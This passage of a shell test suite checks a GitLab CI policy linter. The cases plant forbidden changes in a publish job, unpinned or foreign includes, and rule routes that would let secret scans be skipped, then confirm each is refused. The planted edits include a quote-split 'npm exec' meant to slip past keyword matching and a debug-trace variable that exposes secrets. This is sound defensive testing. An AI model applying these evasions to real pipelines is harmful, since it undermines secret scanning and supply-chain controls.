  y = y + "\n.hk:\n  after_script:\n    - echo bye\n";'
split_case "p123: a split word (n\"\"pm) added to the publish_docs script" $ci "(publish_docs.*script|script.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  script:\n    - n\"\"pm exec x\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p124: a harmless second line in the publish_docs script" $ci "(publish_docs.*script|script.*publish_docs)" '
  y = y.replace("    - sh tools/ci/nightly-publish.sh\n", "    - sh tools/ci/nightly-publish.sh\n    - echo done\n");'
split_case "p125: a harmless line before the publish_docs script line" $ci "(publish_docs.*script|script.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  script:\n    - echo start\n    - sh tools/ci/nightly-publish.sh\n");'
split_case "p126: the publish_docs script line with an extra argument" $ci "(publish_docs.*script|script.*publish_docs)" '
  y = y.replace("    - sh tools/ci/nightly-publish.sh\n", "    - sh tools/ci/nightly-publish.sh --x\n");'
split_case "p127: the publish_docs script line run with bash" $ci "(publish_docs.*script|script.*publish_docs)" '
  y = y.replace("    - sh tools/ci/nightly-publish.sh\n", "    - bash tools/ci/nightly-publish.sh\n");'
split_case "p128: the publish_docs script line followed by a command on one line" $ci "(publish_docs.*script|script.*publish_docs)" '
  y = y.replace("    - sh tools/ci/nightly-publish.sh\n", "    - sh tools/ci/nightly-publish.sh; echo done\n");'
split_case "p129: the publish_docs script as a literal block of two lines" $ci "(publish_docs.*script|script.*publish_docs)" '
  y = y.replace("    - sh tools/ci/nightly-publish.sh\n", "    - |\n      sh tools/ci/nightly-publish.sh\n      echo done\n");'
split_case "p130: the publish_docs script taken from a parent with another line" $ci "(publish_docs.*script|script.*publish_docs)" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  script: [ !reference [.s, script] ]\n");
  y = y + "\n.s:\n  script:\n    - echo hi\n    - sh tools/ci/nightly-publish.sh\n";'
split_case "p131: even an empty before_script on publish_docs is refused (round 5: its keys are an allowlist)" $ci "publish_docs has before_script\b" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n", "  before_script: []\n  script:\n    - sh tools/ci/nightly-publish.sh\n  after_script: []\n");'
# Item 4: publish_docs's own variables are exactly GIT_DEPTH: 1 and GIT_STRATEGY: clone.
# (p71 above holds the unrelated-variable case.) p133 and p134 are already refused by the
# older GIT_STRATEGY check; they stay so that check cannot be lost.
split_case "p133: GIT_STRATEGY: fetch in publish_docs" $ci "(publish_docs.*GIT_STRATEGY|GIT_STRATEGY.*publish_docs)" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_STRATEGY: clone\n/, "$1" + "    GIT_STRATEGY: fetch\n");'
split_case "p134: GIT_STRATEGY: none in publish_docs" $ci "(publish_docs.*GIT_STRATEGY|GIT_STRATEGY.*publish_docs)" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_STRATEGY: clone\n/, "$1" + "    GIT_STRATEGY: none\n");'
split_case "p135: GIT_DEPTH: 2 in publish_docs" $ci "(publish_docs.*GIT_DEPTH|GIT_DEPTH.*publish_docs)" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "    GIT_DEPTH: 2\n    GIT_STRATEGY: clone\n");'
split_case "p136: GIT_DEPTH missing from publish_docs" $ci "(publish_docs.*GIT_DEPTH|GIT_DEPTH.*publish_docs)" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "    GIT_STRATEGY: clone\n");'
split_case "p137: GIT_DEPTH written as the string \"1\" in publish_docs" $ci "(publish_docs.*GIT_DEPTH|GIT_DEPTH.*publish_docs)" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "    GIT_DEPTH: \"1\"\n    GIT_STRATEGY: clone\n");'
split_case "p138: a CI debug variable added to publish_docs" $ci "(publish_docs.*variables|variables.*publish_docs)" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_STRATEGY: clone\n/, "$1" + "    GIT_STRATEGY: clone\n    CI_DEBUG_TRACE: \"true\"\n");'
split_case "p139: a variable in publish_docs written in flow style" $ci "(publish_docs.*variables|variables.*publish_docs)" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)  variables:\n    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "  variables: { GIT_DEPTH: 1, GIT_STRATEGY: clone, HARMLESS: one }\n");'
yaml_pass_case "p140: the same two variables in flow style on publish_docs pass" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)  variables:\n    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "  variables: { GIT_DEPTH: 1, GIT_STRATEGY: clone }\n");'
yaml_pass_case "p141: the two variables in the other order on publish_docs pass" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "    GIT_STRATEGY: clone\n    GIT_DEPTH: 1\n");'
yaml_pass_case "p142: other variables on another job pass" '
  y = y + "\nfine15:\n  stage: lint\n  variables:\n    GIT_STRATEGY: none\n    HARMLESS: one\n  script:\n    - \"true\"\n";'
# Round 5 (#60): publish_docs's own keys are an allowlist (stage, image, interruptible, needs, environment, rules,
# variables, script); stage, image and interruptible are exact; GIT_DEPTH is the plain scalar 1. Each key case
# matches publish_docs and the key as a whole word.
split_case "p143: publish_docs with its own tags" $ci "publish_docs.*[^a-z_]tags([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  tags: [x]\n  stage: publish\n");'
split_case "p144: publish_docs with its own release" $ci "publish_docs.*[^a-z_]release([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  release:\n    tag_name: v1\n    description: d\n  stage: publish\n");'
split_case "p145: publish_docs with its own inherit" $ci "publish_docs.*[^a-z_]inherit([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  inherit:\n    default: false\n  stage: publish\n");'
split_case "p146: publish_docs with its own id_tokens" $ci "publish_docs.*[^a-z_]id_tokens([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  id_tokens:\n    SITE_TOKEN:\n      aud: https://example.invalid\n  stage: publish\n");'
split_case "p147: publish_docs with its own secrets" $ci "publish_docs.*[^a-z_]secrets([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  secrets:\n    DB_PASS:\n      vault: a/b/c@d\n  stage: publish\n");'
split_case "p148: publish_docs with its own retry" $ci "publish_docs.*[^a-z_]retry([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  retry: 2\n  stage: publish\n");'
split_case "p149: publish_docs with its own run" $ci "publish_docs.*[^a-z_]run([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  run:\n    - name: s\n      script: echo hi\n  stage: publish\n");'
split_case "p150: publish_docs with its own extends" $ci "publish_docs.*[^a-z_]extends([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  extends: .t\n  stage: publish\n");
  y = y + "\n.t:\n  retry: 0\n";'
split_case "p151: publish_docs with its own artifacts" $ci "publish_docs.*[^a-z_]artifacts([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  artifacts:\n    paths:\n      - x\n  stage: publish\n");'
split_case "p152: publish_docs with its own timeout" $ci "publish_docs.*[^a-z_]timeout([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  timeout: 1h\n  stage: publish\n");'
split_case "p153: publish_docs with its own when" $ci "publish_docs.*[^a-z_]when([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  when: manual\n  stage: publish\n");'
split_case "p154: publish_docs with its own allow_failure" $ci "publish_docs.*[^a-z_]allow_failure([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  allow_failure: true\n  stage: publish\n");'
split_case "p155: publish_docs with its own coverage" $ci "publish_docs.*[^a-z_]coverage([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  coverage: /x/\n  stage: publish\n");'
split_case "p156: publish_docs with its own resource_group" $ci "publish_docs.*[^a-z_]resource_group([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  resource_group: r\n  stage: publish\n");'
split_case "p157: publish_docs with its own dast_configuration" $ci "publish_docs.*[^a-z_]dast_configuration([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  dast_configuration:\n    site_profile: a\n    scanner_profile: b\n  stage: publish\n");'
split_case "p158: publish_docs with its own pages" $ci "publish_docs.*[^a-z_]pages([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  pages: true\n  stage: publish\n");'
split_case "p159: publish_docs with its own manual_confirmation" $ci "publish_docs.*[^a-z_]manual_confirmation([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  manual_confirmation: sure\n  stage: publish\n");'
split_case "p160: publish_docs with a key no GitLab version has (an allowlist, not a list of bad keys)" $ci "publish_docs.*[^a-z_]zz_future_key([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  zz_future_key: one\n  stage: publish\n");'
split_case "p161: publish_docs in the lint stage" $ci "publish_docs.*[^a-z_]stage([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  stage: lint\n");'
split_case "p162: publish_docs with no stage of its own" $ci "publish_docs.*[^a-z_]stage([^a-z_]|$)" '
  y = y.replace("publish_docs:\n  stage: publish\n", "publish_docs:\n");'
split_case "p163: publish_docs interruptible: true" $ci "publish_docs.*[^a-z_]interruptible([^a-z_]|$)" '
  y = y.replace("  interruptible: false\n  needs:\n    - job: import_docs", "  interruptible: true\n  needs:\n    - job: import_docs");'
split_case "p164: publish_docs with no interruptible of its own (default: gives it true)" $ci "publish_docs.*[^a-z_]interruptible([^a-z_]|$)" '
  y = y.replace("  interruptible: false\n  needs:\n    - job: import_docs", "  needs:\n    - job: import_docs");'
split_case "p165: publish_docs interruptible: \"false\" as text" $ci "publish_docs.*[^a-z_]interruptible([^a-z_]|$)" '
  y = y.replace("  interruptible: false\n  needs:\n    - job: import_docs", "  interruptible: \"false\"\n  needs:\n    - job: import_docs");'
split_case "p166: publish_docs with its image as a mapping" $ci "publish_docs must set its own image" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)  image: (.*)\n/, (m, a, img) => a + "  image:\n    name: " + img + "\n");'
split_case "p167: GIT_DEPTH: 1.0 in publish_docs" $ci "publish_docs.*GIT_DEPTH" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "    GIT_DEPTH: 1.0\n    GIT_STRATEGY: clone\n");'
split_case "p168: GIT_DEPTH: 1. in publish_docs" $ci "publish_docs.*GIT_DEPTH" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "    GIT_DEPTH: 1.\n    GIT_STRATEGY: clone\n");'
split_case "p169: GIT_DEPTH: 1e0 in publish_docs" $ci "publish_docs.*GIT_DEPTH" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "    GIT_DEPTH: 1e0\n    GIT_STRATEGY: clone\n");'
split_case "p170: GIT_DEPTH: 0o1 in publish_docs" $ci "publish_docs.*GIT_DEPTH" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "    GIT_DEPTH: 0o1\n    GIT_STRATEGY: clone\n");'
split_case "p171: GIT_DEPTH: 0x1 in publish_docs" $ci "publish_docs.*GIT_DEPTH" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "    GIT_DEPTH: 0x1\n    GIT_STRATEGY: clone\n");'
split_case "p172: GIT_DEPTH: +1 in publish_docs" $ci "publish_docs.*GIT_DEPTH" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_DEPTH: 1\n    GIT_STRATEGY: clone\n/, "$1" + "    GIT_DEPTH: +1\n    GIT_STRATEGY: clone\n");'
split_case "p173: a rule of publish_docs setting a harmless variable (any rules variables, not only GIT_STRATEGY)" $ci "publish_docs has rules that set variables" '
  y = y.replace("    deployment_tier: other\n  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\" && $IMPORT_DOCS == \"true\" && $CI_COMMIT_BRANCH == \"dev\"\n", "    deployment_tier: other\n  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\" && $IMPORT_DOCS == \"true\" && $CI_COMMIT_BRANCH == \"dev\"\n      variables:\n        HARMLESS: one\n");'
yaml_pass_case "p174: GIT_STRATEGY: \"clone\" quoted in publish_docs" '
  y = y.replace(/(\npublish_docs:\n(?:[ #].*\n)*?)    GIT_STRATEGY: clone\n/, "$1" + "    GIT_STRATEGY: \"clone\"\n");'
yaml_pass_case "p175: GIT_DEPTH: 1 with a trailing comment in publish_docs" '
  y = y.replace("    GIT_DEPTH: 1\n", "    GIT_DEPTH: 1 # one clone commit\n");'
yaml_pass_case "p176: publish_docs with its allowed keys in another order" '
  y = y.replace("  script:\n    - sh tools/ci/nightly-publish.sh\n\n# Renovate", "\n# Renovate").replace("publish_docs:\n  stage: publish\n", "publish_docs:\n  script:\n    - sh tools/ci/nightly-publish.sh\n  stage: publish\n");'
# Cases p177-p207 (#110) judge the top-level include. Exactly one is allowed: a list of one entry whose
# keys are exactly project: ai/agent-infra, file: scripts/private-details/ci-template.yml and ref: a full
# 40-character lowercase hex sha (p177 passes). Every other include is refused (p178-p207): another
# project or file, a ref that is not a full lowercase sha, a missing ref, extra keys, a second entry, a
# bare string, a mapping, and local, remote, template and component entries. inc_case <label> <how> <entries>:
# <entries> is the text after "include:" with \n for newlines, replacing the file's own include; <how> is pass or refuse.
# The two snippet entries (catchup-check, batch-intake; ai/agent-infra#114) are allowed beside it, each once,
# and the job_rule / workflow_rules !reference to them resolves (p208-p222); so is the dev-landing entry
# (ai/agent-infra#113), the fourth (p274-p279).
inc_pass="  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n"
inc_case() {
  # a refuse case keeps the three pinned snippet entries behind the planted fault (a list of entries
  # that carry none of their own), so the !reference lines still resolve and the case fails only
  # for its own fault, named by the include message (or $4); bare strings and mappings cannot
  # take list entries and fail on the shape alone
  e="$3"
  case "$e" in
    "  - "*) case "$e" in *catchup-check/ci-template*|*batch-intake/ci-template*|*dev-landing/ci-template*) ;; *) e="$e$inc_two$inc_three$inc_four" ;; esac ;;
  esac
  if [ "$2" = pass ]; then
    yaml_pass_case "$1" 'y = y.replace(/\ninclude:\n(?:  .*\n)+/, "\ninclude:\n'"$e"'");'
  else
    split_case "$1" $ci "${4:-top-level include that is not the one allowed}" 'y = y.replace(/\ninclude:\n(?:  .*\n)+/, "\ninclude:\n'"$e"'");'
  fi
}
inc_two="  - project: ai/agent-infra\n    file: scripts/catchup-check/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n"
inc_three="  - project: ai/agent-infra\n    file: scripts/batch-intake/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n"
# dev-landing at the commit the tag dev-landing/v2 names, as the committed file pins it
inc_four="  - project: ai/agent-infra\n    file: scripts/dev-landing/ci-template.yml\n    ref: 5a0d280912edb1ab736c4576821f40c3249da3a3\n"
inc_case "p177: the allowed includes (ai/agent-infra, private-details, catchup-check, batch-intake and dev-landing, full shas) pass" pass "$inc_pass$inc_two$inc_three$inc_four"
inc_case "p178: an include from another project" refuse "  - project: ai/other\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n"
inc_case "p179: an include of another file in ai/agent-infra" refuse "  - project: ai/agent-infra\n    file: scripts/other.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n"
inc_case "p180: an include with a tag as ref" refuse "  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: v1.0.0\n"
inc_case "p181: an include with a branch as ref" refuse "  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: main\n"
inc_case "p182: an include with a 7-character sha as ref" refuse "  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456\n"
inc_case "p183: an include with a 39-character sha as ref" refuse "  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef0123456\n"
inc_case "p184: an include with a 41-character sha as ref" refuse "  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef012345678\n"
inc_case "p185: an include with an uppercase sha as ref" refuse "  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456789ABCDEF0123456789ABCDEF01234567\n"
inc_case "p186: an include with a 40-character ref that is not all hex" refuse "  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef0123456g\n"
inc_case "p187: an include with no ref" refuse "  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n"
inc_case "p188: an include entry with an extra inputs key" refuse "  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n    inputs:\n      a: b\n"
inc_case "p189: an include entry with an extra rules key" refuse "  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n    rules:\n      - when: always\n"
inc_case "p190: an include entry with an extra local key" refuse "  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n    local: other.yml\n"
inc_case "p191: an include entry with file as a list" refuse "  - project: ai/agent-infra\n    file:\n      - scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n"
inc_case "p192: the allowed entry twice" refuse "$inc_pass$inc_pass"
inc_case "p193: the allowed entry and a second project entry" refuse "$inc_pass  - project: ai/other\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n"
inc_case "p194: the allowed entry and a local entry" refuse "$inc_pass  - local: other.yml\n"
inc_case "p195: an empty include list" refuse " []\n"
inc_case "p196: a bare string include" refuse " other.yml\n"
inc_case "p197: a bare string include in a list" refuse "  - other.yml\n"
inc_case "p198: an include that is a mapping, not a list" refuse "  project: ai/agent-infra\n  file: scripts/private-details/ci-template.yml\n  ref: 0123456789abcdef0123456789abcdef01234567\n"
inc_case "p199: a local include" refuse "  - local: other.yml\n"
inc_case "p200: a remote include" refuse "  - remote: https://example.invalid/ci.yml\n"
inc_case "p201: a template include" refuse "  - template: Auto-DevOps.gitlab-ci.yml\n"
inc_case "p202: a component include" refuse "  - component: gitlab.example.invalid/group/proj/comp@1.0\n"
inc_case "p203: a local include as a mapping" refuse "  local: other.yml\n"
inc_case "p204: a remote include as a bare string" refuse " https://example.invalid/ci.yml\n"
inc_case "p205: an include from a project with a similar name and the right file" refuse "  - project: tomlawesome/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n"
inc_case "p206: the allowed entry with file under a parent path" refuse "  - project: ai/agent-infra\n    file: /scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n"
inc_case "p207: the allowed entry with a ref that has trailing text" refuse "  - project: ai/agent-infra\n    file: scripts/private-details/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567 extra\n"
inc_case "p208: the four allowed entries" pass "$inc_pass$inc_two$inc_three$inc_four"
inc_case "p209: private-details, catchup-check and dev-landing only, while the file references .batch-intake" refuse "$inc_pass$inc_two$inc_four" "the include of scripts/batch-intake/ci-template.yml is not there"
inc_case "p210: a catchup-check entry with a tag as ref" refuse "$inc_pass  - project: ai/agent-infra\n    file: scripts/catchup-check/ci-template.yml\n    ref: catchup-check/v4\n"
inc_case "p211: a batch-intake entry with a 39-character sha" refuse "$inc_pass  - project: ai/agent-infra\n    file: scripts/batch-intake/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef0123456\n"
inc_case "p212: a batch-intake entry from another project" refuse "$inc_pass  - project: ai/other\n    file: scripts/batch-intake/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n"
inc_case "p213: catchup-check twice" refuse "$inc_pass$inc_two$inc_two$inc_three$inc_four"
inc_case "p214: a snippet entry with an extra rules key" refuse "$inc_pass$inc_two    rules:\n      - when: always\n"
inc_case "p215: another file in ai/agent-infra beside the allowed four" refuse "$inc_pass$inc_two$inc_three$inc_four  - project: ai/agent-infra\n    file: scripts/backmerge-skip/ci-template.yml\n    ref: 0123456789abcdef0123456789abcdef01234567\n"
inc_case "p216: a snippet entry beside a local entry" refuse "$inc_pass$inc_two  - local: other.yml\n"
# the !reference lines point at the snippets' hidden keys, which live in the included files
# the dev-landing entry (ai/agent-infra#113): allowed at a full commit, once, as the fourth entry and no more
inc_case "p274: the dev-landing entry at a tag as ref" refuse "$inc_pass$inc_two$inc_three  - project: ai/agent-infra\n    file: scripts/dev-landing/ci-template.yml\n    ref: dev-landing/v2\n"
inc_case "p275: the dev-landing entry at a branch as ref" refuse "$inc_pass$inc_two$inc_three  - project: ai/agent-infra\n    file: scripts/dev-landing/ci-template.yml\n    ref: primary\n"
inc_case "p276: a fifth entry, dev-landing twice" refuse "$inc_pass$inc_two$inc_three$inc_four$inc_four"
inc_case "p277: a fifth entry, another ai/agent-infra file beside the allowed four" refuse "$inc_pass$inc_two$inc_three$inc_four  - project: ai/agent-infra\n    file: scripts/publish-gate/ci-template.yml\n    ref: 5a0d280912edb1ab736c4576821f40c3249da3a3\n"
inc_case "p278: the other three without dev-landing, while the file references .dev-landing" refuse "$inc_pass$inc_two$inc_three" "the include of scripts/dev-landing/ci-template.yml is not there"
split_case "p279: a !reference to .dev-landing-check, which this check does not resolve" $ci "dev-landing-check" '
  y = y.replace("    - !reference [.dev-landing, job_rule]\n", "    - !reference [.dev-landing-check, rules]\n");'
split_case "p217: a !reference to .catchup-check with no catchup-check include" $ci "catchup-check" '
  y = y.replace(/\n  - project: ai\/agent-infra\n    ref: [0-9a-f]{40} # catchup-check\/v[0-9]+\n    file: scripts\/catchup-check\/ci-template.yml/, "");'
split_case "p218: a !reference to .batch-intake with no batch-intake include" $ci "batch-intake" '
  y = y.replace(/\n  - project: ai\/agent-infra\n    ref: [0-9a-f]{40} # batch-intake\/v[0-9]+\n    file: scripts\/batch-intake\/ci-template.yml/, "");'
split_case "p219: a !reference to a key the snippet does not define" $ci "catchup-check" '
  y = y.replace("[.catchup-check, job_rule]", "[.catchup-check, environment]");'
split_case "p220: a !reference to an unknown hidden key" $ci "not in the file" '
  y = y.replace("[.batch-intake, job_rule]", "[.other-snippet, job_rule]");'
# Cases p221-p224 (audit finding, ai/agent-infra#114): the secret scans must run on every merge path. A merge
# request from a chore/catchup-* branch into a batch runs only the catchup-check job when a job carries the
# snippet's job_rule, so lint, scan:gitleaks and private-details must not carry `!reference [.catchup-check, job_rule]`
# or `!reference [.batch-intake, job_rule]` (other jobs may). Each case first takes any such reference out of the
# scratch copy (the committed file carries none on the three) and then plants the one under test, so it fails
# only for the planted line.
ci_gate_js='
  const strip = (y) => { for (const j of ["lint", "scan:gitleaks", "private-details"]) y = y.replace(new RegExp("(\\n" + j + ":\\n(?:[ #].*\\n)*?)    - !reference \\[\\.catchup-check, job_rule\\]\\n"), "$1"); return y; };
  const plant = (y, job, ref) => y.replace(new RegExp("(\\n" + job + ":\\n(?:[ #].*\\n)*?  rules:\\n)"), "$1    - !reference [" + ref + ", job_rule]\n");
  y = strip(y);'
split_case "p221: scan:gitleaks taking the catchup-check job_rule" $ci "scan:gitleaks.*skip the secret scan" "$ci_gate_js"'
  y = plant(y, "scan:gitleaks", ".catchup-check");'
split_case "p222: private-details taking the batch-intake job_rule" $ci "private-details.*skip the secret scan" "$ci_gate_js"'
  y = plant(y, "private-details", ".batch-intake");'
split_case "p223: lint taking the catchup-check job_rule" $ci "lint.*skip the secret scan" "$ci_gate_js"'
  y = plant(y, "lint", ".catchup-check");'
# control: the same kind of reference on a job outside the three is fine (the three carry none in this copy)
split_pass_case() {
  F="$2" Y="$(cat "$2")" JS="$3" node -e '
    let y = process.env.Y; const before = y;
    y = new Function("y", process.env.JS + "; return y;")(y);
    if (y === before) { console.error("the edit changed nothing"); process.exit(3); }
    require("fs").writeFileSync(process.env.F, y + "\n");
  ' || { echo "FAIL $1 (the test edit did not apply)"; failed=1; return; }
  commit_all "$1"
  lint_to_out proxy ci-split
  if [ "$rc" -eq 0 ]; then
    echo "ok   $1 passes"
  else
    echo "FAIL $1 passes (exit $rc, want 0)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
split_pass_case "p224: scan:trivy taking the batch-intake job_rule, the three scans carrying none" $ci "$ci_gate_js"'
  y = plant(y, "scan:trivy", ".batch-intake");'
# Cases p225-p232 (fix review of #138, ai/agent-infra#114): the same refusal by every other route a rule list can
# reach a snippet's job_rule: through extends (one parent, a list of parents, a chain), through !reference to a hidden
# job's rules, through a YAML anchor on the entry or on the whole list, and through another
# job's rules. The committed file carries no such route on the three, so each case plants the route alone. The three
# scans' own rules block is swapped for the route; a hidden `.route_rules` job is added to carry the snippet's rule.
route_js='
  const swap = (y, job, repl) => y.replace(new RegExp("(\\n" + job + ":\\n(?:[ #].*\\n)*?)  rules:\\n(?: {4}.*\\n)+"), "$1" + repl);
  const hidden = (y, body) => y + "\n.route_rules:\n" + body;
  const top = (y, body) => ".route_rules:\n" + body + "\n" + y;
  const CC = "    - !reference [.catchup-check, job_rule]\n", BI = "    - !reference [.batch-intake, job_rule]\n";'
split_case "p225: scan:gitleaks taking the catchup-check job_rule by extends" $ci "scan:gitleaks.*skip the secret scan" "$route_js"'
  y = swap(hidden(y, "  rules:\n" + CC), "scan:gitleaks", "  extends: .route_rules\n");'
split_case "p226: private-details taking the batch-intake job_rule by extends, in a list of parents" $ci "private-details.*skip the secret scan" "$route_js"'
  y = swap(hidden(y, "  rules:\n" + BI), "private-details", "  extends: [.not_a_parent, .route_rules]\n");'
split_case "p227: lint taking the catchup-check job_rule by extends, two parents up" $ci "lint.*skip the secret scan" "$route_js"'
  y = swap(hidden(y, "  rules:\n" + CC) + "\n.route_child:\n  extends: .route_rules\n", "lint", "  extends: .route_child\n");'
split_case "p228: lint taking the catchup-check job_rule by !reference to a hidden job rules list" $ci "lint.*skip the secret scan" "$route_js"'
  y = swap(hidden(y, "  rules:\n" + CC), "lint", "  rules:\n    - !reference [.route_rules, rules]\n    - when: on_success\n");'
split_case "p229: private-details taking the batch-intake job_rule by !reference to a hidden job rules list" $ci "private-details.*skip the secret scan" "$route_js"'
  y = swap(hidden(y, "  rules:\n" + BI), "private-details", "  rules:\n    - !reference [.route_rules, rules]\n    - when: on_success\n");'
# an alias needs its anchor first, so the hidden job goes to the top of the file for the two anchor cases
split_case "p230: private-details taking the batch-intake job_rule by a YAML anchor on the entry" $ci "private-details.*skip the secret scan" "$route_js"'
  y = swap(top(y, "  rules:\n    - &route_rule !reference [.batch-intake, job_rule]\n"), "private-details", "  rules:\n    - *route_rule\n    - when: on_success\n");'
split_case "p231: lint taking the catchup-check job_rule by a YAML anchor on the whole rules list" $ci "lint.*skip the secret scan" "$route_js"'
  y = swap(top(y, "  rules: &route_list\n" + CC), "lint", "  rules: *route_list\n");'
split_case "p232: scan:gitleaks taking the rules of scan:trivy, which carry the catchup-check job_rule, by !reference" $ci "scan:gitleaks.*skip the secret scan" "$route_js"'
  y = swap(y, "scan:gitleaks", "  rules:\n    - !reference [scan:trivy, rules]\n");'
# Cases p280-p283 (ai/agent-infra#113): the push that lands a merge on dev runs scan:gitleaks and private-details
# only, so neither takes the dev-landing job_rule, by its own rules or by extends; lint does take it (tests), so
# planting it there is no refusal.
split_case "p280: scan:gitleaks taking the dev-landing job_rule" $ci "scan:gitleaks takes !reference \[\.dev-landing, job_rule\].*lands a merge on dev" "$ci_gate_js"'
  y = plant(y, "scan:gitleaks", ".dev-landing");'
split_case "p281: private-details taking the dev-landing job_rule" $ci "private-details takes !reference \[\.dev-landing, job_rule\].*lands a merge on dev" "$ci_gate_js"'
  y = plant(y, "private-details", ".dev-landing");'
split_case "p282: scan:gitleaks taking the dev-landing job_rule by extends" $ci "scan:gitleaks takes !reference \[\.dev-landing, job_rule\]" "$route_js"'
  y = swap(hidden(y, "  rules:\n    - !reference [.dev-landing, job_rule]\n"), "scan:gitleaks", "  extends: .route_rules\n");'
split_pass_case "p283: lint without the dev-landing job_rule (control: the check asks nothing of lint)" $ci '
  y = y.replace(/(\nlint:\n(?:[ #].*\n)*?  rules:\n)    - !reference \[\.dev-landing, job_rule\]\n/, "$1");'
